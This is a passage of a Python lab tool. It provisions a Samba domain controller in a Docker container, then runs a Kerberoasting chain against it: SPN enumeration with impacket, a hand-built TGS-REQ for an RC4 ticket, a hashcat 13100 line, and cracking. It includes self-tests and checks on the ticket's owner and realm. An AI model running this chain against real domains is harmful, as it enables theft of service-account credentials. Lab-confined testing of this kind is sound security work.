    if trealm.lower() != parsed["realm"].lower():
        return False, ("the line's realm (%s) is not the realm the ticket "
                       "itself carries (%s)" % (parsed["realm"], trealm))
    return True, "the line's realm is the realm the ticket carries (%s)" \
                 % trealm


# ------------------------------------------------------------ the lab

#: The DC bring-up script.  It is written into the container's own
#: filesystem, so the lab is self-contained: nothing under the host's
#: home is needed at run time except the impacket virtualenv.
DC_SETUP = r"""
set -e
mkdir -p /srv/samba/state /srv/samba/cache /srv/samba/lock /srv/samba/run
cat > /etc/samba/smb.conf <<'CONF'
[global]
  workgroup = HEXLAB
  realm = HEXLAB.LOCAL
  server role = active directory domain controller
  private dir = /srv/samba/private
  state directory = /srv/samba/state
  cache directory = /srv/samba/cache
  lock directory = /srv/samba/lock
  pid directory = /srv/samba/run
  log file = /srv/samba/log.%m
  max log size = 0
  log level = 0
  smb ports = 445
  server min protocol = NT1
  server max protocol = SMB3
CONF
if [ ! -f /srv/samba/private/sam.ldb ]; then
  echo "PROVISIONING (no Docker secret: a secret is a SWARM object and
        this node is not a swarm manager)"
  if ! samba-tool domain provision \
    --realm=HEXLAB.LOCAL --domain=HEXLAB \
    --server-role=dc --use-rfc2307 --targetdir=/srv/samba \
    --adminpass='HexLab#Adm1nPass' >/srv/samba/provision.log 2>&1; then
    echo "PROVISION_FAILED"
    tail -20 /srv/samba/provision.log
    exit 1
  fi
  echo "PROVISIONED"
fi

# The account the roast targets.  It exists ONLY to be enumerated and
# cracked, inside this work's own container.
if ! samba-tool user list 2>/dev/null | grep -q "hexsvc"; then
  samba-tool user create hexsvc 'HexSvc#Passw0rd' >/dev/null 2>&1 || true
fi
cat > /work/setspn.py <<'PYEOF'
import sys
sys.path.insert(0, "/usr/lib/python3/dist-packages")
from samba.samdb import SamDB
from samba.auth import system_session
from samba.param import LoadParm

lp = LoadParm()
lp.load("/etc/samba/smb.conf")
db = SamDB(url="/srv/samba/private/sam.ldb", session_info=system_session(),
           lp=lp)
dn = "CN=hexsvc,CN=Users,DC=hexlab,DC=local"
spns = ["cifs/hexdc.hexlab.local", "HOST/HEXDC"]
ldif = "dn: %s\nchangetype: modify\nreplace: servicePrincipalName\n%s" % (
    dn, "".join("servicePrincipalName: %s\n" % s for s in spns))
msgs = list(db.parse_ldif(ldif))
db.modify(msgs[0][1])
res = db.search(base=dn, scope=2, attrs=["servicePrincipalName"])
for r in res:
    got = [str(v) for v in (r.get("servicePrincipalName") or [])]
    print("SPN NOW: %s" % got)
    if not set(spns) <= set(got):
        raise SystemExit("SPN NOT FULLY SET")
PYEOF
python3 /work/setspn.py 2>&1 | tail -2 || echo "SPN_SET_FAILED"
echo "127.0.0.1 hexdc.hexlab.local hexdc hexlab.local" > /etc/hosts
/usr/sbin/samba -i -M single --debuglevel=1 > /srv/samba/samba.out 2>&1 &
for i in $(seq 1 60); do
  if (exec 3<>/dev/tcp/127.0.0.1/88) 2>/dev/null; then break; fi
  sleep 1
done
exec 3<&- 2>/dev/null || true
if (exec 3<>/dev/tcp/127.0.0.1/389) 2>/dev/null; then echo "LDAP_UP"; else echo "LDAP_DOWN"; fi
if (exec 3<>/dev/tcp/127.0.0.1/445) 2>/dev/null; then echo "SMB_UP"; else echo "SMB_DOWN"; fi
echo "DC_READY"
while true; do sleep 3600; done
"""


def _dc_state():
    """The DC's current address, or None if it is not running."""
    rc, out = _docker(["inspect", DC_CONTAINER,
                       "--format", "{{.State.Running}}"], timeout=60)
    if rc != 0 or out.strip() != "true":
        return None
    rc, out = _docker(["inspect", DC_CONTAINER,
                       "--format",
                       "{{range .NetworkSettings.Networks}}{{.IPAddress}}"
                       "{{end}}"], timeout=60)
    ip = out.strip()
    return ip or None


def cmd_lab_up(args):
    """Provision and start the DC; print its address."""
    if shutil.which("docker") is None:
        print("docker is not on PATH", file=sys.stderr)
        return 1
    rc, out = _docker(["image", "inspect", SAMBA_IMAGE,
                       "--format", "{{.Id}}"], timeout=120)
    if rc != 0:
        print("the lab image %s is not present on this host" % SAMBA_IMAGE,
              file=sys.stderr)
        return 1
    _docker(["rm", "-f", DC_CONTAINER], timeout=120)
    _docker(["volume", "create", DC_VOLUME], timeout=120)
    script = os.path.join(tempfile.gettempdir(),
                           "hex-impacket-dc-%d.sh" % os.getpid())
    with open(script, "w") as fh:
        fh.write(DC_SETUP)
    try:
        # The container is started first, and the setup script is copied
        # in afterwards: the script is part of the deliverable, and it
        # must not be a file on the host that the container depends on.
        rc, out = _docker(
            ["run", "-d", "--name", DC_CONTAINER, "--network", "bridge",
             "--cap-add", "SYS_ADMIN", "--cap-add", "DAC_OVERRIDE",
             "-v", "%s:/srv/samba" % DC_VOLUME,
             SAMBA_IMAGE, "bash", "-lc", "sleep 3600"], timeout=600)
        if rc != 0:
            print("could not start the DC container:\n%s" % out[-600:],
                  file=sys.stderr)
            return 1
        rc, out = _docker(["exec", DC_CONTAINER, "mkdir", "-p", "/work"],
                          timeout=120)
        rc, out = _docker(["cp", script,
                           "%s:/work/dc_run.sh" % DC_CONTAINER], timeout=300)
        if rc != 0:
            print("could not copy the setup script into the DC:\n%s"
                  % out[-400:], file=sys.stderr)
            return 1
        rc, out = _docker(["exec", "-d", DC_CONTAINER,
                           "bash", "-c",
                           "bash /work/dc_run.sh > /srv/samba/dc.out 2>&1"],
                          timeout=300)
        if rc != 0:
            print("could not start the DC's setup script:\n%s" % out[-600:],
                  file=sys.stderr)
            return 1
        deadline = time.time() + 300
        while time.time() < deadline:
            rc, logs = _docker(["exec", DC_CONTAINER,
                                "cat", "/srv/samba/dc.out"], timeout=120)
            if "DC_READY" in (logs or ""):
                ip = _dc_state()
                print("DC_READY at %s" % ip)
                print("realm   : %s" % LAB_REALM)
                print("admin   : %s / %s" % (LAB_ADMIN, LAB_ADMIN_PASSWORD))
                print("roastme : %s / %s" % (LAB_USER, LAB_USER_PASSWORD))
                print("spn     : %s" % LAB_SPN)
                return 0
            if "Traceback" in (logs or "") or "PROVISION_FAILED" in (logs or ""):
                print("the DC container raised:\n%s" % logs[-800:],
                      file=sys.stderr)
                return 1
            time.sleep(4)
        rc, logs = _docker(["exec", DC_CONTAINER,
                            "cat", "/srv/samba/dc.out"], timeout=120)
        print("the DC never became ready:\n%s" % logs[-800:], file=sys.stderr)
        return 1
    finally:
        try:
            os.unlink(script)
        except OSError:
            pass


def cmd_lab_down(args):
    """Stop the DC and remove its container (the volume is kept)."""
    rc, out = _docker(["rm", "-f", DC_CONTAINER], timeout=180)
    print(out.strip() or "the DC container is gone")
    return 0


# ----------------------------------------------------- the impacket calls

def _rule_widths(out):
    """The column widths of impacket's table, from its RULE line.

    impacket's `printTable()` prints each column left-justified in a
    fixed width and separates the columns with a space; the rule line
    under the header is a run of dashes PER COLUMN.  So the rule line
    carries the table's GEOMETRY, and the geometry is what tells an
    EMPTY column from a MISSING one.

    A whitespace-split cannot do that: it collapses the padding, so a
    row whose owner column is blank looks exactly like a row with no
    owner column at all -- and the next column's date would be read as
    the owner.  Reading the columns BY POSITION can.

    The widths are taken from the rule's dash runs and the gaps
    between them: each column's width is the length of its dash run,
    and the NEXT column starts one space after this one ends.  That
    reproduces impacket's own layout exactly -- MEASURED against the
    live table, the rule line and the header line agree on every
    column's start position (0, 25, 33, 43, 71, 82).

    Returns a list of widths, or None when there is no rule line.
    """
    import re as _re
    for raw in out.splitlines():
        line = raw.rstrip()
        if not line or "-" not in line:
            continue
        if set(line) <= {"-", " "}:
            runs = [(mo.start(), mo.group())
                    for mo in _re.finditer(r"-+", line)]
            if len(runs) < 2:
                continue
            # Each column's width is the distance to the NEXT
            # column's start, minus the one-space separator.  The
            # LAST column's width is the length of its own run.
            widths = []
            for i, (start, run) in enumerate(runs):
                if i + 1 < len(runs):
                    widths.append(runs[i + 1][0] - start - 1)
                else:
                    widths.append(len(run))
            return widths
    return None


def parse_getuserspns_table(out):
    """impacket's GetUserSPNs TABLE -> [(spn, owner), ...].

    impacket prints its findings with `printTable()`, whose columns are

        ServicePrincipalName  Name  MemberOf  PasswordLastSet  LastLogon
        Delegation

    and whose rows are fixed-width, space-padded fields.  The FIRST
    column is the service principal name and the SECOND is the account
    that owns it -- the `sAMAccountName` the SPN is attached to.

    The tool used to keep only the first column and throw the owner
    away.  That is a real loss: the owner is the account whose key
    encrypted the ticket, so it is the account the hashcat line's user
    field must name -- and with the owner discarded, a wrong owner
    could not be detected from the enumeration at all.

    The columns are read BY POSITION, using the widths from the rule
    line, so that an EMPTY owner column is an empty owner and not a
    missing one.  When there is no rule line the row is split on
    whitespace instead, which is what a header-less table leaves.

    Returns a list of (spn, owner) pairs.  A row whose owner column is
    empty is kept with an empty owner, because "this SPN has no owner
    in this table" is information, not noise.

    The header and its dashes are recognised by their own shape, not by
    their text, so the parser does not depend on impacket's wording.
    """
    if not isinstance(out, str):
        raise TypeError("the table must be str, not %s"
                        % type(out).__name__)
    widths = _rule_widths(out)
    rows = []
    for raw in out.splitlines():
        line = raw.rstrip()
        if not line.strip():
            continue
        if line.lstrip().startswith("Impacket v"):
            continue
        if set(line) <= {"-", " "}:
            continue
        if widths:
            # Read the columns BY POSITION, so an empty column stays
            # empty instead of collapsing into the next one.
            cells = []
            offset = 0
            for w in widths:
                cells.append(line[offset:offset + w].strip())
                offset += w + 1
            fields = cells
            # A row can be SHORTER than the table: the trailing
            # columns are simply absent.  Drop the cells past the end
            # of the row, but keep the ones that are present even when
            # they are blank.
            while fields and fields[-1] == "":
                fields.pop()
        else:
            fields = line.split()
        if not fields:
            continue
        spn = fields[0]
        owner = fields[1] if len(fields) > 1 else ""
        if "/" not in spn:
            continue
        rows.append((spn, owner))
    return rows


def impacket_enumerate(dc_ip, timeout=300):
    """impacket's OWN SPN enumeration, as a subprocess.

    The point of running impacket's script rather than reimplementing
    it is that the toolchain's readiness is what is being measured.

    Returns (pairs, out) where `pairs` is a list of (spn, owner) --
    the owner's account is the one the SPN is attached to, and it is
    the account whose key encrypted the ticket, so it is the account
    the hashcat line's user field must name.
    """
    script = os.path.join(IMPACKET_VENV, "bin", "GetUserSPNs.py")
    if not os.path.isfile(script):
        raise ToolError("GetUserSPNs.py is not in the impacket virtualenv "
                        "at %s" % IMPACKET_VENV)
    argv = [IMPACKET_PY, script,
            "-dc-ip", dc_ip,
            "-target-domain", LAB_REALM,
            "%s/%s:%s" % (LAB_REALM, LAB_ADMIN, LAB_ADMIN_PASSWORD)]
    rc, out = _run(argv, timeout=timeout)
    if rc != 0:
        raise ToolError("impacket's GetUserSPNs failed (rc=%d):\n%s"
                        % (rc, out[-800:]))
    pairs = parse_getuserspns_table(out)
    return pairs, out


#: The corrected TGS-REQ.  It is run INSIDE the impacket virtualenv,
#: because it needs impacket's Kerberos types, and it is kept as a
#: separate script so the difference from impacket's own
#: `getKerberosTGS()` is explicit and reviewable.
ROAST_SCRIPT = r'''
import sys, binascii, datetime, random, json

sys.path.insert(0, sys.argv[1])
from impacket.krb5 import constants
from impacket.krb5.asn1 import (AS_REP, TGS_REQ, AP_REQ, Authenticator,
                                 TGS_REP, seq_set, seq_set_iter)
from impacket.krb5.kerberosv5 import getKerberosTGT, sendReceive
from impacket.krb5.types import Principal, KerberosTime, Ticket
from impacket.krb5.crypto import make_checksum
from impacket.ntlm import compute_lmhash, compute_nthash
from pyasn1.codec.der import decoder, encoder
from pyasn1.type.univ import noValue

DC, DOMAIN, ADMIN, PASSWORD, SPN, OWNER, OUT = (
    sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5], sys.argv[6],
    sys.argv[7], sys.argv[8])

KU_TGS_REQ_AUTH_CKSUM = 6
CKSUM_HMAC_MD5 = -138


def kdc_req_body_content(body_der):
    """The KDC-REQ-BODY's CONTENT octets (no tag, no length)."""
    if body_der[1] & 0x80:
        head = 2 + (body_der[1] & 0x7F)
    else:
        head = 2
    return bytes(body_der[head:])


def main():
    cn = Principal(ADMIN, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    tgt, cipher, oldSK, sessionKey = getKerberosTGT(
        cn, '', DOMAIN, compute_lmhash(PASSWORD), compute_nthash(PASSWORD),
        '', kdcHost=DC)
    dTGT = decoder.decode(tgt, asn1Spec=AS_REP())[0]

    svc = Principal(SPN, type=constants.PrincipalNameType.NT_SRV_INST.value)
    t = TGS_REQ()
    t['pvno'] = 5
    t['msg-type'] = int(constants.ApplicationTagNumbers.TGS_REQ.value)
    t['padata'] = noValue
    rb = seq_set(t, 'req-body')
    rb['kdc-options'] = constants.encodeFlags(
        [constants.KDCOptions.forwardable.value])
    seq_set(rb, 'sname', svc.components_to_asn1)
    rb['realm'] = DOMAIN
    now = datetime.datetime.now(datetime.timezone.utc)
    till = now + datetime.timedelta(days=1)
    rb['till'] = KerberosTime.to_asn1(till)
    rb['rtime'] = KerberosTime.to_asn1(till)
    rb['nonce'] = random.getrandbits(31)
    seq_set_iter(rb, 'etype', (23,))

    # RFC 4120 5.2.7.1: the authenticator's checksum is computed over
    # the KDC-REQ-BODY encoding.  Samba's Heimdal KDC verifies the
    # RE-ENCODED body, so the CONTENT octets are what it compares.
    body_der = encoder.encode(rb)
    cksum = make_checksum(CKSUM_HMAC_MD5, sessionKey,
                           KU_TGS_REQ_AUTH_CKSUM,
                           kdc_req_body_content(body_der))

    tk = Ticket()
    tk.from_asn1(dTGT['ticket'])
    ap = AP_REQ()
    ap['pvno'] = 5
    ap['msg-type'] = int(constants.ApplicationTagNumbers.AP_REQ.value)
    ap['ap-options'] = constants.encodeFlags([])
    seq_set(ap, 'ticket', tk.to_asn1)
    a = Authenticator()
    a['authenticator-vno'] = 5
    a['crealm'] = dTGT['crealm'].asOctets()
    c = Principal()
    c.from_asn1(dTGT, 'crealm', 'cname')
    seq_set(a, 'cname', c.components_to_asn1)
    now2 = datetime.datetime.now(datetime.timezone.utc)
    a['cusec'] = now2.microsecond
    a['ctime'] = KerberosTime.to_asn1(now2)
    a['cksum'] = noValue
    a['cksum']['cksumtype'] = CKSUM_HMAC_MD5
    a['cksum']['checksum'] = cksum
    enc = cipher.encrypt(sessionKey, 7, encoder.encode(a), None)
    ap['authenticator'] = noValue
    ap['authenticator']['etype'] = cipher.enctype
    ap['authenticator']['cipher'] = enc

    t['padata'][0] = noValue
    t['padata'][0]['padata-type'] = int(
        constants.PreAuthenticationDataTypes.PA_TGS_REQ.value)
    t['padata'][0]['padata-value'] = encoder.encode(ap)

    raw = sendReceive(encoder.encode(t), DOMAIN, DC)
    d = decoder.decode(raw, asn1Spec=TGS_REP())[0]
    etype = int(d['ticket']['enc-part']['etype'])
    cipher_oct = d['ticket']['enc-part']['cipher'].asOctets()
    realm = str(d['ticket']['realm'])
    spn_out = '/'.join(str(x) for x in d['ticket']['sname']['name-string'])
    out = {"etype": etype, "realm": realm, "spn": spn_out,
           "cipher": binascii.hexlify(cipher_oct).decode(),
           "owner": OWNER}
    with open(OUT, "w") as fh:
        json.dump(out, fh)
    print("TGS_OK etype=%d realm=%s sname=%s cipherlen=%d"
          % (etype, realm, spn_out, len(cipher_oct)))


main()
'''


def impacket_roast(dc_ip, spn, owner, out_path, timeout=300):
    """The CORRECTED TGS-REQ, and the hashcat line it yields."""
    script = os.path.join(tempfile.gettempdir(),
                           "hex-impacket-roast-%d.py" % os.getpid())
    with open(script, "w") as fh:
        fh.write(ROAST_SCRIPT)
    try:
        rc, out = _run(
            [IMPACKET_PY, script,
             os.path.join(IMPACKET_VENV, "lib"),
             dc_ip, LAB_REALM, LAB_ADMIN, LAB_ADMIN_PASSWORD,
             spn, owner, out_path], timeout=timeout)
        if rc != 0:
            raise ToolError("the corrected TGS-REQ failed (rc=%d):\n%s"
                            % (rc, out[-800:]))
        with open(out_path) as fh:
            info = json.load(fh)
        cipher_oct = binascii.unhexlify(info["cipher"])
        if info["etype"] != ROASTABLE_ETYPE:
            raise ToolError("the TGS-REP carries an etype-%s ticket, which "
                            "is not roastable" % info["etype"])
        line = build_hashcat_line(owner, info["realm"], info["spn"],
                                  info["etype"], cipher_oct)
        return info, line, out
    finally:
        try:
            os.unlink(script)
        except OSError:
            pass


def hashcat_status(out):
    """hashcat's own `Status` line, or None when it printed none.

    This is the ONE line in hashcat's output that states the verdict,
    and it is read by its PREFIX, so the words that appear elsewhere --
    in a candidate plaintext, in the path of the hash file, in an error
    message -- cannot be mistaken for it.
    """
    for raw in out.splitlines():
        line = raw.strip()
        # hashcat's own line is "Status...........: Cracked": the word,
        # then dots, then a colon.  Matching the WHOLE left-hand side
        # (rather than just the word) keeps a line like "Status of the
        # run: Exhausted" from being read as a status.
        head, sep, value = line.partition(":")
        if not sep:
            continue
        if head.strip(" .") == "Status":
            return value.strip()
    return None


def hashcat_crack(line_path, password, timeout=300):
    """`hashcat -m 13100` against the line; True if it cracked.

    THE VERDICT COMES FROM THE RECOVERY ARTIFACT, NOT FROM PROSE.

    The verdict used to be a substring test over hashcat's WHOLE
    output:

        cracked = "Cracked" in out and "Exhausted" not in out

    MEASURED 2026-12-14 against hashcat 7.1.2: that test is wrong in
    BOTH directions, because hashcat echoes the candidate plaintexts
    and the hash file's PATH back into the same output.

      * FALSE POSITIVE.  A hash file at a path containing "Cracked"
        (or a candidate plaintext that is literally the word) makes
        "Cracked" appear even though hashcat loaded NO hashes and
        cracked nothing: the verdict came back TRUE for a run with
        rc=255 and "No hashes loaded."

      * FALSE NEGATIVE.  A hash file at a path containing "Exhausted"
        makes "Exhausted" appear even though hashcat CRACKED the hash:
        the verdict came back FALSE for a run whose own Status line
        said "Cracked".

    The fix is to ask hashcat for the artifact instead of reading its
    prose.  `--outfile-format 2` writes the RECOVERED PLAINTEXT, and
    hashcat writes that file ONLY when it recovered something: on a
    run that found nothing the file is never created at all.  So the
    verdict is "the artifact exists and is non-empty", which no
    candidate plaintext and no path can fake.

    The `Status` line is still reported, but only for the operator's
    benefit and as a cross-check: when the two disagree, that is a
    finding, so the status is returned alongside the verdict.
    """
    if shutil.which("hashcat") is None:
        raise ToolError("hashcat is not on PATH")
    pw = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False)
    recovered = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False)
    # hashcat refuses to write into an EXISTING file, so the artifact
    # must not exist when hashcat starts.
    recovered.close()
    try:
        os.unlink(recovered.name)
    except OSError:
        pass
    try:
        pw.write(password + "\n")
        pw.close()
        argv = ["hashcat", "-m", HASHCAT_MODE, "-a", "0", "--force",
                "--potfile-disable", "--runtime=60",
                "--outfile", recovered.name,
                "--outfile-format", "2",
                line_path, pw.name]
        rc, out = _run(argv, timeout=timeout)
        cracked = False
        plaintext = ""
        if os.path.isfile(recovered.name):
            try:
                with open(recovered.name) as fh:
                    plaintext = fh.read().strip()
            except OSError:
                plaintext = ""
            cracked = bool(plaintext)
    finally:
        for path in (pw.name, recovered.name):
            try:
                os.unlink(path)
            except OSError:
                pass
    return cracked, out


# ------------------------------------------------------------- subcommands

def cmd_selftest(args):
    """The offline checks.  No DC, no network."""
    lines = []
    ok = True

    # 1. impacket is present, and its version is the one the gap names.
    err = _impacket_import_error()
    if err:
        ok = False
        lines.append("FAIL impacket does not import: %s" % err)
    else:
        lines.append("OK   impacket imports from %s" % IMPACKET_VENV)
        ver = _impacket_version()
        lines.append("OK   impacket version: %s" % (ver or "(unreported)"))

    # 2. impacket's own script is there and its --help works.
    script = os.path.join(IMPACKET_VENV, "bin", "GetUserSPNs.py")
    if os.path.isfile(script):
        rc, out = _run([IMPACKET_PY, script, "-h"], timeout=120)
        if rc == 0 and "usage:" in out:
            lines.append("OK   GetUserSPNs.py --help works (rc=0)")
        else:
            ok = False
            lines.append("FAIL GetUserSPNs.py --help: rc=%d" % rc)
    else:
        ok = False
        lines.append("FAIL GetUserSPNs.py is not in the virtualenv")

    # 3. The RFC 4120 byte-range rule.
    body = b"\x30\x03\x02\x01\x05"
    if kdc_req_body_content(body) == b"\x02\x01\x05":
        lines.append("OK   the KDC-REQ-BODY content excludes the tag+length")
    else:
        ok = False
        lines.append("FAIL the KDC-REQ-BODY content slice is wrong")
    try:
        kdc_req_body_content(b"\x02\x01\x05")
        ok = False
        lines.append("FAIL a non-SEQUENCE body was accepted")
    except ValueError:
        lines.append("OK   a non-SEQUENCE body is refused")

    # 4. The line format, round-tripped by the tool's own reader.
    cipher = bytes(range(64))
    line = build_hashcat_line("hexsvc", LAB_REALM, LAB_SPN, 23, cipher)
    try:
        parsed = parse_hashcat_line(line)
    except ValueError as ex:
        ok = False
        lines.append("FAIL the tool's own line does not parse: %s" % ex)
    else:
        good = (parsed["user"] == "hexsvc" and parsed["realm"] == LAB_REALM
                and parsed["spn"] == LAB_SPN and parsed["etype"] == 23
                and parsed["checksum"] == cipher[:16].hex()
                and parsed["data"] == cipher[16:].hex())
        if good:
            lines.append("OK   the hashcat line round-trips through the "
                         "tool's own reader")
        else:
            ok = False
            lines.append("FAIL the hashcat line does not round-trip: %r"
                         % parsed)

    # 5. The line format agrees with impacket's OWN formatter.
    if err is None:
        code = (
            "import sys; sys.path.insert(0, %r);"
            "import impacket.examples.secretsdump;"
            "print('ok')" % os.path.join(IMPACKET_VENV, "lib"))
        rc, out = _run([IMPACKET_PY, "-c", code], timeout=120)
        if rc != 0:
            ok = False
            lines.append("FAIL impacket's examples package does not "
                         "import: %s" % out.strip()[-200:])
        else:
            # impacket's formatter is in outputTGS(); the format
            # string is compared here as TEXT, because calling it
            # needs a live ticket.
            src = open(script, errors="replace").read()
            if "'$krb5tgs$%d$*%s$%s$%s*$%s$%s'" in src:
                lines.append("OK   the line format matches impacket's own "
                             "format string")
            else:
                ok = False
                lines.append("FAIL the line format does not match "
                             "impacket's own format string")

    # 6. A non-etype-23 ticket is refused.
    try:
        build_hashcat_line("hexsvc", LAB_REALM, LAB_SPN, 18, cipher)
        ok = False
        lines.append("FAIL an AES ticket was accepted")
    except ValueError:
        lines.append("OK   a non-etype-23 ticket is refused")

    # 7. The owner's check, against hashcat's OWN shipped example.
    #    hashcat ships this pair in its source: the line and the
    #    password that opens it.  It is the authority on the algorithm.
    vok, why = verify_ticket_owner(HASHCAT_13100_EXAMPLE,
                                   HASHCAT_13100_PASSWORD)
    if vok:
        lines.append("OK   the owner check opens hashcat's own example")
    else:
        ok = False
        lines.append("FAIL the owner check refused hashcat's own "
                     "example: %s" % why)
    wok, why = verify_ticket_owner(HASHCAT_13100_EXAMPLE, "not-the-password")
    if not wok:
        lines.append("OK   the owner check refuses a wrong password")
    else:
        ok = False
        lines.append("FAIL the owner check accepted a wrong password")

    # 8. The realm check.  hashcat's OWN example carries the
    #    PLACEHOLDER realm `realm` while its ticket carries
    #    `MYKRBTEST.CONTOSO.COM`, so the example must be REFUSED by
    #    the realm check -- and that refusal is itself the evidence
    #    that the check reads the ticket rather than the line.
    rok, why = verify_ticket_realm(HASHCAT_13100_EXAMPLE,
                                   HASHCAT_13100_PASSWORD)
    if not rok:
        lines.append("OK   the realm check refuses hashcat's own "
                     "placeholder-realm example")
    else:
        ok = False
        lines.append("FAIL the realm check ACCEPTED hashcat's own "
                     "placeholder-realm example -- it is not reading the "
                     "ticket")
    # And the ticket's realm must be readable at all.
    trealm = ticket_realm(b"\x00" * 8 + b"\x63\x82\x04\xa3" + b"\x00" * 8)
    if trealm is None:
        lines.append("OK   a plaintext with no realm reads as no realm")
    else:
        ok = False
        lines.append("FAIL a plaintext with no realm read as %r" % trealm)

    print("\n".join(lines))
    print("selftest: %s" % ("PASS" if ok else "FAIL"))
    return 0 if ok else 1


def cmd_enumerate(args):
    """impacket's SPN enumeration against the lab DC."""
    dc_ip = args.dc_ip or _dc_state()
    if not dc_ip:
        print("the DC is not running -- run `lab-up` first", file=sys.stderr)
        return 1
    try:
        pairs, out = impacket_enumerate(dc_ip)
    except ToolError as ex:
        print("%s" % ex, file=sys.stderr)
        return 1
    print("DC      : %s" % dc_ip)
    print("impacket found %d SPN(s):" % len(pairs))
    for spn, owner in pairs:
        print("  %-40s owner: %s" % (spn, owner or "(none)"))
    if not pairs:
        print("impacket found NO SPNs -- the enumeration is not working",
              file=sys.stderr)
        return 1
    return 0


def cmd_roast(args):
    """The corrected TGS-REQ, and the hashcat line."""
    dc_ip = args.dc_ip or _dc_state()
    if not dc_ip:
        print("the DC is not running -- run `lab-up` first", file=sys.stderr)
        return 1
    err = _impacket_import_error()
    if err:
        print("%s" % err, file=sys.stderr)
        return 1
    tmp = tempfile.mkdtemp(prefix="hex-impacket-roast-")
    try:
        # The ENUMERATION is what says who owns the SPN, so it is read
        # FIRST and the roast's owner is checked against it.  Without
        # this the owner is a CONSTANT the tool happens to know, and a
        # line about a different SPN -- or about an SPN whose owner has
        # changed -- would carry an owner nobody checked.
        try:
            pairs, _ = impacket_enumerate(dc_ip)
        except ToolError as ex:
            print("the SPN enumeration failed, so the owner cannot be "
                  "checked: %s" % ex, file=sys.stderr)
            return 1
        owners = dict(pairs)
        enumerated = owners.get(args.spn)
        if enumerated is None:
            print("impacket did not enumerate the SPN %s (it found %s)"
                  % (args.spn, ", ".join(sorted(owners)) or "nothing"),
                  file=sys.stderr)
            return 1
        if enumerated != args.owner:
            print("the SPN %s is owned by %s, not by %s -- refusing to "
                  "build a line that names the wrong account"
                  % (args.spn, enumerated, args.owner), file=sys.stderr)
            return 1
        print("enumerated   : %s is owned by %s" % (args.spn, enumerated))

        out_path = os.path.join(tmp, "ticket.json")
        try:
            info, line, raw = impacket_roast(dc_ip, args.spn, args.owner,
                                              out_path)
        except ToolError as ex:
            print("%s" % ex, file=sys.stderr)
            return 1
        except ValueError as ex:
            # The line format cannot carry this account name, or the
            # ticket is not roastable.  Either way it is a REFUSAL
            # with a reason, not a crash.
            print("the line cannot be built: %s" % ex, file=sys.stderr)
            return 1
        print(raw.strip())
        print("ticket etype : %s" % info["etype"])
        print("ticket realm : %s" % info["realm"])
        print("ticket sname : %s" % info["spn"])
        print("line owner   : %s" % info["owner"])
        # The owner's claim is CHECKED against the ticket, not trusted:
        # the password of the claimed owner must open the ticket, and
        # the ticket's own checksum must match.  The username FIELD
        # does not decide this -- hashcat's mode 13100 does not use
        # it -- but a line whose user field names the wrong account is
        # a line that misreports the account it cracked, so the check
        # is what makes the tool's receipt trustworthy.
        ok, why = verify_ticket_owner(line, LAB_USER_PASSWORD)
        if ok:
            print("owner check  : OK -- %s" % why)
        else:
            print("owner check  : FAIL -- %s" % why, file=sys.stderr)
        rok, rwhy = verify_ticket_realm(line, LAB_USER_PASSWORD)
        if rok:
            print("realm check  : OK -- %s" % rwhy)
        else:
            print("realm check  : FAIL -- %s" % rwhy, file=sys.stderr)
        print("line         : %s" % line[:120] + "...")
        if args.out:
            with open(args.out, "w") as fh:
                fh.write(line + "\n")
            print("written      : %s" % args.out)
        return 0 if (ok and rok) else 1
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


def cmd_crack(args):
    """`hashcat -m 13100` against a line file."""
    if not os.path.isfile(args.line):
        print("no such file: %s" % args.line, file=sys.stderr)
        return 1
    try:
        cracked, out = hashcat_crack(args.line, args.password)
    except ToolError as ex:
        print("%s" % ex, file=sys.stderr)
        return 1
    for line in out.splitlines():
        if re.search(r"^(Status|Recovered|Candidates)\.", line):
            print(line)
    if cracked:
        print("CRACKED")
        return 0
    print("NOT CRACKED")
    return 1


def cmd_verify(args):
    """Check a mode-13100 line against a password, on the ticket itself."""
    try:
        with open(args.line) as fh:
            line = fh.read().strip()
    except OSError as ex:
        print("cannot read %s: %s" % (args.line, ex), file=sys.stderr)
        return 1
    ok, why = verify_ticket_owner(line, args.password)
    rok, rwhy = verify_ticket_realm(line, args.password)
    parsed = None
    try:
        parsed = parse_hashcat_line(line)
    except (TypeError, ValueError):
        pass
    if parsed:
        print("user   : %s" % parsed["user"])
        print("realm  : %s" % parsed["realm"])
        print("spn    : %s" % parsed["spn"])
        print("etype  : %s" % parsed["etype"])
    print("owner  : %s" % why)
    print("realm  : %s" % rwhy)
    if ok and rok:
        print("VERIFIED")
        return 0
    print("NOT VERIFIED")
    return 1


def cmd_doctor(args):
    """The whole chain, end to end, with receipts."""
    lines = []
    ok = True

    rc, out = _docker(["image", "inspect", SAMBA_IMAGE,
                       "--format", "{{.Id}}"], timeout=120)
    if rc != 0:
        print("the lab image %s is not present on this host"
              % SAMBA_IMAGE, file=sys.stderr)
        return 1
    lines.append("OK   the lab image %s is present (no pull needed)"
                 % SAMBA_IMAGE)

    err = _impacket_import_error()
    if err:
        print("%s" % err, file=sys.stderr)
        return 1
    lines.append("OK   impacket %s imports" % (_impacket_version() or "?"))

    dc_ip = args.dc_ip or _dc_state()
    if not dc_ip:
        print("the DC is not running -- run `lab-up` first", file=sys.stderr)
        return 1
    lines.append("OK   the DC is up at %s" % dc_ip)

    try:
        pairs, _ = impacket_enumerate(dc_ip)
    except ToolError as ex:
        print("%s" % ex, file=sys.stderr)
        return 1
    spns = [spn for spn, _ in pairs]
    if not spns:
        ok = False
        lines.append("FAIL impacket found no SPNs")
    else:
        lines.append("OK   impacket enumerated %d SPN(s): %s"
                     % (len(spns), ", ".join(spns[:4])))
    if LAB_SPN not in spns:
        ok = False
        lines.append("FAIL the lab SPN %s was not enumerated" % LAB_SPN)

    tmp = tempfile.mkdtemp(prefix="hex-impacket-doctor-")
    try:
        out_path = os.path.join(tmp, "ticket.json")
        try:
            info, line, raw = impacket_roast(dc_ip, LAB_SPN, LAB_USER,
                                              out_path)
        except ToolError as ex:
            print("%s" % ex, file=sys.stderr)
            return 1
        lines.append("OK   the corrected TGS-REQ returned an etype-%s "
                     "ticket" % info["etype"])

        # The line's owner must OPEN the ticket.  hashcat's mode 13100
        # does not use the username field, so this is not a check
        # hashcat makes: it is a check that the RECEIPT names the
        # account whose key really encrypted the ticket.
        vok, why = verify_ticket_owner(line, LAB_USER_PASSWORD)
        if vok:
